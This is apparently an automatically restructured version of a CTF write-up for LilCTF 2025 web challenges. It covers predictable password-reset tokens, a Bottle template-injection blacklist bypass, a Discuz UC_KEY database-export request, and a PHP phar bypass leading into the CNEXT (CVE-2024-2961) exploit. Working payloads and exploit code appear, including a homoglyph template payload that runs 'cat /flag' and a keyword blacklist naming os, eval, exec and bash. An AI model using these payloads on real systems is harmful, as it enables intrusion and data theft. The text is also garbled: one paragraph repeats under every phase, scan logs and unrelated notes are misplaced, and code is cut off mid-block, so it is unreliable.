# LilCTF 2025 Writeup by Team Volcania

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D1EEB2232D5D27B5`
> Repository: Lil-House/LilCTF-2025
> Original path: players-writeup/Volcania/README.md
> Source: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/Volcania/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** LilCTF 2025
**Difficulty:** 

## Description

数据库关系如下 通过这里的注释，可以猜到题目大概与random伪随机有关系，如果拿到seed，就可以预测random生成的随机值 题目提到的 RCE 相关代码 通过访问 /server_info 能看到服务器启动时间 在忘记密码 /forget_password 里面，有 uuid v8 UUID v8 根据 random 算结果，印证前面猜想，所以忘记密码的重置 token 是可预测的 用生成的token来重置密码登录admin用户 根据题目要求，年份大于 2066 年 写个能够弹大于2066年的时间API，部署在 Vercel 更换api后就能执行命令了 然后就可以反弹shell了，注意/bin/bash是不存在的，要用/bin/sh 这里我用python -c来反弹shell

## Concept

数据库关系如下 通过这里的注释，可以猜到题目大概与random伪随机有关系，如果拿到seed，就可以预测random生成的随机值 题目提到的 RCE 相关代码 通过访问 /server_info 能看到服务器启动时间 在忘记密码 /forget_password 里面，有 uuid v8 UUID v8 根据 random 算结果，印证前面猜想，所以忘记密码的重置 token 是可预测的 用生成的token来重置密码登录admin用户 根据题目要求，年份大于 2066 年 写个能够弹大于2066年的时间API，部署在 Vercel 更换api后就能执行命令了 然后就可以反弹shell了，注意/bin/bash是不存在的，要用/bin/sh 这里我用python -c来反弹shell

## Objective

Reproduce the documented solution for LilCTF 2025 Writeup by Team Volcania and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Ekko Note
- Ekko Note (command 2)
- Ekko Note (command 3)
- ez_bottle

## Tools

curl, netcat, python, pwntools, checksec, file, docker, pycryptodome, sage

## Phases

### analysis: Ekko Note

数据库关系如下 通过这里的注释，可以猜到题目大概与random伪随机有关系，如果拿到seed，就可以预测random生成的随机值 题目提到的 RCE 相关代码 通过访问 /server_info 能看到服务器启动时间 在忘记密码 /forget_password 里面，有 uuid v8 UUID v8 根据 random 算结果，印证前面猜想，所以忘记密码的重置 token 是可预测的 用生成的token来重置密码登录admin用户 根据题目要求，年份大于 2066 年 写个能够弹大于2066年的时间API，部署在 Vercel 更换api后就能执行命令了 然后就可以反弹shell了，注意/bin/bash是不存在的，要用/bin/sh 这里我用python -c来反弹shell

```python
# 欸我艹这两行代码测试用的忘记删了，欸算了都发布了，我们都在用力地活着，跟我的下班说去吧。
# 反正整个程序没有一个地方用到random库。应该没有什么问题。
import random
random.seed(SERVER_START_TIME)
```

### analysis: Ekko Note (command 2)

数据库关系如下 通过这里的注释，可以猜到题目大概与random伪随机有关系，如果拿到seed，就可以预测random生成的随机值 题目提到的 RCE 相关代码 通过访问 /server_info 能看到服务器启动时间 在忘记密码 /forget_password 里面，有 uuid v8 UUID v8 根据 random 算结果，印证前面猜想，所以忘记密码的重置 token 是可预测的 用生成的token来重置密码登录admin用户 根据题目要求，年份大于 2066 年 写个能够弹大于2066年的时间API，部署在 Vercel 更换api后就能执行命令了 然后就可以反弹shell了，注意/bin/bash是不存在的，要用/bin/sh 这里我用python -c来反弹shell

```python
@app.route('/execute_command', methods=['GET', 'POST'])
@login_required
def execute_command():
    result = check_time_api()
    if result is None:
        flash("API死了啦，都你害的啦。", "danger")
        return redirect(url_for('dashboard'))

    if not result:
        flash('2066年才完工哈，你可以穿越到2066年看看', 'danger')
        return redirect(url_for('dashboard'))

    if request.method == 'POST':
        command = request.form.get('command')
        os.system(command) # 什么？你说安全？不是，都说了还没完工催什么。
        return redirect(url_for('execute_command'))

    return render_template('execute_command.html')
```

### analysis: Ekko Note (command 3)

数据库关系如下 通过这里的注释，可以猜到题目大概与random伪随机有关系，如果拿到seed，就可以预测random生成的随机值 题目提到的 RCE 相关代码 通过访问 /server_info 能看到服务器启动时间 在忘记密码 /forget_password 里面，有 uuid v8 UUID v8 根据 random 算结果，印证前面猜想，所以忘记密码的重置 token 是可预测的 用生成的token来重置密码登录admin用户 根据题目要求，年份大于 2066 年 写个能够弹大于2066年的时间API，部署在 Vercel 更换api后就能执行命令了 然后就可以反弹shell了，注意/bin/bash是不存在的，要用/bin/sh 这里我用python -c来反弹shell

Documented artifact:
{
    "current_time": 1755223998.0369895,
    "server_start_time": 1755223563.5477479
}

### analysis: **ez_bottle**

黑名单如下 题目会对上传的zip进行解压缩，然后读取文件并对文件内容进行模板渲染后输出 看到可以模板注入的地方，一开始想可能可以 %include '/flag'，可以绕过过滤条件 但是 %include('/flag') 返回 Error rendering template: Warning: Use of deprecated feature or API. (Deprecated in Bottle-0.12) Cause: Use of absolute path for template name. Fix: Refer to templates with names or paths relative to the lookup path. 看来不行，尝试使用异形相近字符绕过，利用unicode编码标准化来实现绕过，因为在进行黑名单检测的时候这些字符还是异形的，在bottle渲染时会进行规范化，通过raise来显示flag，当然或许也可以写文件？ 新建一个 payload.txt 文件 压缩成 payload.zip，上传

```python
BLACK_DICT = ["{", "}", "os", "eval", "exec", "sock", "", "bul", "class", "?", ":", "bash", "_", "globals","get", "open"]
```

### analysis: **ez_bottle** (command 2)

黑名单如下 题目会对上传的zip进行解压缩，然后读取文件并对文件内容进行模板渲染后输出 看到可以模板注入的地方，一开始想可能可以 %include '/flag'，可以绕过过滤条件 但是 %include('/flag') 返回 Error rendering template: Warning: Use of deprecated feature or API. (Deprecated in Bottle-0.12) Cause: Use of absolute path for template name. Fix: Refer to templates with names or paths relative to the lookup path. 看来不行，尝试使用异形相近字符绕过，利用unicode编码标准化来实现绕过，因为在进行黑名单检测的时候这些字符还是异形的，在bottle渲染时会进行规范化，通过raise来显示flag，当然或许也可以写文件？ 新建一个 payload.txt 文件 压缩成 payload.zip，上传

Documented artifact:
% import ºs
% flag=ºs.pºpen('cat /flag').read()
% raise Exception(flag)

### analysis: **ez_bottle** (command 3)

黑名单如下 题目会对上传的zip进行解压缩，然后读取文件并对文件内容进行模板渲染后输出 看到可以模板注入的地方，一开始想可能可以 %include '/flag'，可以绕过过滤条件 但是 %include('/flag') 返回 Error rendering template: Warning: Use of deprecated feature or API. (Deprecated in Bottle-0.12) Cause: Use of absolute path for template name. Fix: Refer to templates with names or paths relative to the lookup path. 看来不行，尝试使用异形相近字符绕过，利用unicode编码标准化来实现绕过，因为在进行黑名单检测的时候这些字符还是异形的，在bottle渲染时会进行规范化，通过raise来显示flag，当然或许也可以写文件？ 新建一个 payload.txt 文件 压缩成 payload.zip，上传

```bash
curl -X POST -H "Content-Type: multipart/form-data" \ -F "file=@./payload.zip" http://challenge.xinshi.fun:45416/upload
```

### analysis: **我曾有一份工作**

能够看到是 Discuz X3.5，题目说本题允许使用扫描器，扫描一下目录 扫描到了备份文件 www.zip，结合题目描述，没错了，我们走在正确的方向上 发现配置文件里有各种硬编码的 key，微信找到一篇文章，可以通过 UC_KEY 实现导出数据库 https://mp.weixin.qq.com/s/IDkUpjPL0mzSxKOgldHPeQ 整一个 exp GET数据包，填入code导出数据库操作 导出了几个 sql 文件发现 tableid 是以表名字典序排序的，所以 pre_a_flag 在最前面，直接传入 tableid=1 构造 code

```php
define('UC_KEY', 'N8ear1n0q4s646UeZeod130eLdlbqfs1BbRd447eq866gaUdmek7v2D9r9EeS6vb');
```

**Expected:** [15:57:37] 503 -    4KB - /.idea/workspace(2).xml
[15:57:37] 503 -    4KB - /.idea/workspace(4).xml
[15:57:37] 503 -    4KB - /.idea/workspace(3).xml
[15:57:37] 503 -    4KB - /.idea/workspace(5).xml
[15:57:37] 503 -    4KB - /.idea/workspace(7).xml
[15:57:37] 503 -    4KB - /.idea/workspace(6).xml
[16:00:27] 200 -    3KB - /admin.php
[16:02:40] 301 -  169B  - /api  ->  http://challenge.xinshi.fun/api/
[16:02:40] 200 -    1B  - /api/
[16:02:42] 200 -   13B  - /api.php
[16:02:59] 301 -  169B  - /archiver  ->  http://challenge.xinshi.fun/archiver/
[16:04:27] 301 -  169B  - /config  ->  http://challenge.xinshi.fun/config/
[16:04:32] 200 -    1B  - /config/
[16:04:56] 200 -  106B  - /crossdomain.xml
[16:05:02] 301 -  169B  - /data  ->  http://challenge.xinshi.fun/data/
[16:05:03] 200 -    0B  - /data/
[16:05:03] 200 -    0B  - /data/cache/
[16:06:10] 200 -    5KB - /favicon.ico
[16:06:48] 200 -    9KB - /group.php
[16:07:00] 200 -    9KB - /home.php
[16:07:28] 301 -  169B  - /install  ->

### analysis: **我曾有一份工作** (command 2)

能够看到是 Discuz X3.5，题目说本题允许使用扫描器，扫描一下目录 扫描到了备份文件 www.zip，结合题目描述，没错了，我们走在正确的方向上 发现配置文件里有各种硬编码的 key，微信找到一篇文章，可以通过 UC_KEY 实现导出数据库 https://mp.weixin.qq.com/s/IDkUpjPL0mzSxKOgldHPeQ 整一个 exp GET数据包，填入code导出数据库操作 导出了几个 sql 文件发现 tableid 是以表名字典序排序的，所以 pre_a_flag 在最前面，直接传入 tableid=1 构造 code

```php
0) && substr($result, 10, 16) == substr(md5(substr($result, 26).$keyb), 0, 16)) {     
            return substr($result, 26);      
        } else {          
            return '';       
        }    
    } else { 
        return $keyc.str_replace('=', '', base64_encode($result)); 
    } 
}
?>
```

**Expected:** [15:57:37] 503 -    4KB - /.idea/workspace(2).xml
[15:57:37] 503 -    4KB - /.idea/workspace(4).xml
[15:57:37] 503 -    4KB - /.idea/workspace(3).xml
[15:57:37] 503 -    4KB - /.idea/workspace(5).xml
[15:57:37] 503 -    4KB - /.idea/workspace(7).xml
[15:57:37] 503 -    4KB - /.idea/workspace(6).xml
[16:00:27] 200 -    3KB - /admin.php
[16:02:40] 301 -  169B  - /api  ->  http://challenge.xinshi.fun/api/
[16:02:40] 200 -    1B  - /api/
[16:02:42] 200 -   13B  - /api.php
[16:02:59] 301 -  169B  - /archiver  ->  http://challenge.xinshi.fun/archiver/
[16:04:27] 301 -  169B  - /config  ->  http://challenge.xinshi.fun/config/
[16:04:32] 200 -    1B  - /config/
[16:04:56] 200 -  106B  - /crossdomain.xml
[16:05:02] 301 -  169B  - /data  ->  http://challenge.xinshi.fun/data/
[16:05:03] 200 -    0B  - /data/
[16:05:03] 200 -    0B  - /data/cache/
[16:06:10] 200 -    5KB - /favicon.ico
[16:06:48] 200 -    9KB - /group.php
[16:07:00] 200 -    9KB - /home.php
[16:07:28] 301 -  169B  - /install  ->

### analysis: **我曾有一份工作** (command 3)

能够看到是 Discuz X3.5，题目说本题允许使用扫描器，扫描一下目录 扫描到了备份文件 www.zip，结合题目描述，没错了，我们走在正确的方向上 发现配置文件里有各种硬编码的 key，微信找到一篇文章，可以通过 UC_KEY 实现导出数据库 https://mp.weixin.qq.com/s/IDkUpjPL0mzSxKOgldHPeQ 整一个 exp GET数据包，填入code导出数据库操作 导出了几个 sql 文件发现 tableid 是以表名字典序排序的，所以 pre_a_flag 在最前面，直接传入 tableid=1 构造 code

Documented artifact:
GET /api/db/dbbak.php?apptype=discuzx&code=80fb%2B20Q3V%2FYQpzvnEf9xgesEZx0RCRojkNvhQMASf0VXsPoDrf1fpbZDAusut%2BNuNbot53kG9V%2FWcB4%2FlX8TJufryMkiNjDR%2F3kr6HggkcGAMNwwwQN4CxKY7UQhty5LFsirhvC9675h8Q72w
 HTTP/1.1
Host: challenge.xinshi.fun:*****
Accept-Language: zh-CN,zh;q=0.9
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Cookie: j2pU_2132_saltkey=cip55Vvg; j2pU_2132_lastvisit=1755332286; j2pU_2132__refer=%252Fhome.php%253Fmod%253Dspacecp%2526ac%253Dcredit%2526showcredit%253D1; j2pU_2132_seccodecSAmPeT04h59=15.9ae6a76ce20e8fa0f9; j2pU_2132_sid=o6B7bZ; j2pU_2132_lastact=1755338785%09uc.php%09; j2pU_2132_auth=a541vV4igyZgMv4jVwlL5WEuXNNJMM3HIeGOWb%2Bzn%2BGvxug5KOyPPxnUzd8NOsPCtaHEKIrejQ3hoDbqm0eA
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36

**Expected:** [15:57:37] 503 -    4KB - /.idea/workspace(2).xml
[15:57:37] 503 -    4KB - /.idea/workspace(4).xml
[15:57:37] 503 -    4KB - /.idea/workspace(3).xml
[15:57:37] 503 -    4KB - /.idea/workspace(5).xml
[15:57:37] 503 -    4KB - /.idea/workspace(7).xml
[15:57:37] 503 -    4KB - /.idea/workspace(6).xml
[16:00:27] 200 -    3KB - /admin.php
[16:02:40] 301 -  169B  - /api  ->  http://challenge.xinshi.fun/api/
[16:02:40] 200 -    1B  - /api/
[16:02:42] 200 -   13B  - /api.php
[16:02:59] 301 -  169B  - /archiver  ->  http://challenge.xinshi.fun/archiver/
[16:04:27] 301 -  169B  - /config  ->  http://challenge.xinshi.fun/config/
[16:04:32] 200 -    1B  - /config/
[16:04:56] 200 -  106B  - /crossdomain.xml
[16:05:02] 301 -  169B  - /data  ->  http://challenge.xinshi.fun/data/
[16:05:03] 200 -    0B  - /data/
[16:05:03] 200 -    0B  - /data/cache/
[16:06:10] 200 -    5KB - /favicon.ico
[16:06:48] 200 -    9KB - /group.php
[16:07:00] 200 -    9KB - /home.php
[16:07:28] 301 -  169B  - /install  ->

### analysis: **php_jail_is_my_cry**

PHP版本为8.3.0 发现题目对halt这个字符串进行了检查，那么可能正是要绕过这个字符串来实现某些操作 果不其然，找到一篇文章：https://blog.csdn.net/MrWangisgoodboy/article/details/130146658 通过文件包含gzip压缩后的phar文件的反序列化，可以实现运行任意PHP代码 找到一篇文章有讲解这个问题的： 原理：https://mp.weixin.qq.com/s/8Fs4nSTvrSyBW6wlePxbTg 写个 genphar.php 用下面的命令生成通过gz绕过 题目有个提示： // I hide a trick to bypass open_basedir, I'm sure you can find it. 猜测利用点可能在附近，大概率就是cURL 果不其然，我搜索关键词cURL open_basedir 8.3，第一个就是 可以通过file://来读文件，flag果然读不了，/etc/passwd和/proc/self/maps可以读 那么接下来应该就是打cnext漏洞了，php 8.3.0应该可以打 http

```php
compressFiles(Phar::GZ);
$phar->startBuffering();
#$p->setStub("setStub('
addFromString("rubbish", "AAAAAAAAAAA");
$phar->stopBuffering();
?>
```

**Expected:** 由于已经在动调了, 要获取这个rand序列只需要获取异或之后的数据和异或之前的数据即可

### analysis: **php_jail_is_my_cry** (command 2)

PHP版本为8.3.0 发现题目对halt这个字符串进行了检查，那么可能正是要绕过这个字符串来实现某些操作 果不其然，找到一篇文章：https://blog.csdn.net/MrWangisgoodboy/article/details/130146658 通过文件包含gzip压缩后的phar文件的反序列化，可以实现运行任意PHP代码 找到一篇文章有讲解这个问题的： 原理：https://mp.weixin.qq.com/s/8Fs4nSTvrSyBW6wlePxbTg 写个 genphar.php 用下面的命令生成通过gz绕过 题目有个提示： // I hide a trick to bypass open_basedir, I'm sure you can find it. 猜测利用点可能在附近，大概率就是cURL 果不其然，我搜索关键词cURL open_basedir 8.3，第一个就是 可以通过file://来读文件，flag果然读不了，/etc/passwd和/proc/self/maps可以读 那么接下来应该就是打cnext漏洞了，php 8.3.0应该可以打 http

```bash
php -d phar.readonly=0 genphar.php
gzip -c payload.phar > payload.phar.gz
#docker cp ./payload.phar.gz d3aa352543c1:/tmp
```

**Expected:** 由于已经在动调了, 要获取这个rand序列只需要获取异或之后的数据和异或之前的数据即可

### analysis: **php_jail_is_my_cry** (command 3)

PHP版本为8.3.0 发现题目对halt这个字符串进行了检查，那么可能正是要绕过这个字符串来实现某些操作 果不其然，找到一篇文章：https://blog.csdn.net/MrWangisgoodboy/article/details/130146658 通过文件包含gzip压缩后的phar文件的反序列化，可以实现运行任意PHP代码 找到一篇文章有讲解这个问题的： 原理：https://mp.weixin.qq.com/s/8Fs4nSTvrSyBW6wlePxbTg 写个 genphar.php 用下面的命令生成通过gz绕过 题目有个提示： // I hide a trick to bypass open_basedir, I'm sure you can find it. 猜测利用点可能在附近，大概率就是cURL 果不其然，我搜索关键词cURL open_basedir 8.3，第一个就是 可以通过file://来读文件，flag果然读不了，/etc/passwd和/proc/self/maps可以读 那么接下来应该就是打cnext漏洞了，php 8.3.0应该可以打 http

```python
#!/usr/bin/env python3
#
# CNEXT: PHP file-read to RCE (CVE-2024-2961)
# Date: 2024-05-27
# Author: Charles FOL @cfreal_ (LEXFO/AMBIONICS)
#
# TODO Parse LIBC to know if patched
#
# INFORMATIONS
#
# To use, implement the Remote class, which tells the exploit how to send the payload.
#

from __future__ import annotations

import base64
import zlib

from dataclasses import dataclass
from requests.exceptions import ConnectionError, ChunkedEncodingError

from pwn import *
from ten import *
from ten import entry

HEAP_SIZE = 2 * 1024 * 1024
BUG = "劄".encode("utf-8")

class Remote:
    """A helper class to send the payload and download files.
    
    The logic of the exploit is always the same, but the exploit needs to know how to
    download files (/proc/self/maps and libc) and how to send the payload.
    
    The code here serves as an example that attacks a page that looks like:
```

**Expected:** 由于已经在动调了, 要获取这个rand序列只需要获取异或之后的数据和异或之前的数据即可

## Source

- Repository: `Lil-House/LilCTF-2025`
- Path: `players-writeup/Volcania/README.md`
- Commit: `edc97b93dfd2835a3de33409556141894865a0f8`
- URL: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/Volcania/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
